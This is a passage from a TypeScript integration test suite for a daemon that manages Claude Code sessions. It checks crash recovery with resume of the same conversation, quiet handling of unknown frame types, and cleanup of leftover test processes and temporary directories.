  await say(c, sid, "SCENARIO crash 3");
  await c.waitFor(() => c.of(sid).some(n => n.seq > before && n.event.type === "exited"), 10000, "the crash").catch(() => undefined);
  await restartAndSend("a crash", "SCENARIO echo after the crash");
  const last = runsOf(d, sid).at(-1);
  const a: string[] = last?.argv ?? [];
  ok(a.some((x, i) => (x === "--resume" && a[i + 1] === sid) || x === `--resume=${sid}`), `K55 the restarted CLI resumes the same conversation (${short(a.filter(x => x.startsWith("--resume")))})`);
  o.close(); c.close(); await d.teardown();
});

// ---- K56: a frame type the runtime does not know (Claude Code adds them: command_lifecycle) stays out of people's way:
// never a warning in the conversation, at most one quiet record per type
scenario(["K56"], "unknown frame types", async () => {
  const d = await daemon();
  const { c } = await connect(d);
  const { sid } = await claudeSession(c, d);
  await say(c, sid, "SCENARIO lifecycle");
  await turnDone(c, sid);
  await say(c, sid, "SCENARIO lifecycle");
  await turnDone(c, sid, lastSeq(c, sid));
  const about = c.of(sid).map(n => n.event).filter(e => (e.type === "notice" || (e.type === "item.completed" && e.item?.kind === "notice")) && /command_lifecycle/.test(JSON.stringify(e)));
  ok(about.length <= 1 && about.every(e => (e.level ?? e.item?.level ?? "info") === "info"), `K56 six command_lifecycle frames make at most one quiet note, never a warning (${about.length} notes: ${short(about.map(e => e.level ?? e.item?.level))})`);
  ok(textOf(c, sid).includes("Hello from the fake."), "K56 and the turn goes on as usual");
  c.close(); await d.teardown();
});

async function main() {
  for (const s of scenarios) {
    if (ONLY && !s.ids.some(id => ONLY.includes(id))) continue;
    const t0 = Date.now();
    try { await s.fn(); }
    catch (e) { ok(false, `${s.ids[0]} ${s.name}: the scenario ran to the end (${String((e as Error)?.message ?? e).slice(0, 300)})`); }
    if (process.argv.includes("--times")) console.log(`  ${s.name}: ${((Date.now() - t0) / 1000).toFixed(1)} s`);
  }
}
try { await main(); } finally {
  // every daemon still running (a scenario failed before its teardown) stops its sessions and goes
  for (const d of daemons.slice().reverse()) { if (d.ready && d.proc?.exitCode === null && !d.proc.signalCode) await d.teardown(); }
  // the final sweep: a session process still alive (a scenario failed half way) is stopped, so its keeper exits too
  for (const r of roots) {
    const fake = join(r, "fake");
    if (existsSync(fake)) for (const f of readdirSync(fake).filter(x => x.endsWith(".pid"))) {
      const pid = Number(readFileSync(join(fake, f), "utf8"));
      try { process.kill(pid, 0); process.kill(pid, "SIGKILL"); } catch { /* already gone */ }
    }
  }
  await sleep(300);
  for (const r of roots) { try { rmSync(r, { recursive: true, force: true }); } catch { /* best effort */ } }
}
const missing = ONLY ? [] : IDS.filter(id => !counts[id]);
ok(missing.length === 0, `META every plan decision has an assertion (missing ${missing.join(", ")})`);
if (argv.includes("--by-id")) console.log(IDS.map(id => `${id} ${counts[id] ?? 0}`).join(", "));
if (failed) console.log(`seed ${SEED}`);
console.log(`sessions check: ${passed} passed, ${failed} failed`);
process.exit(failed ? 1 : 0);
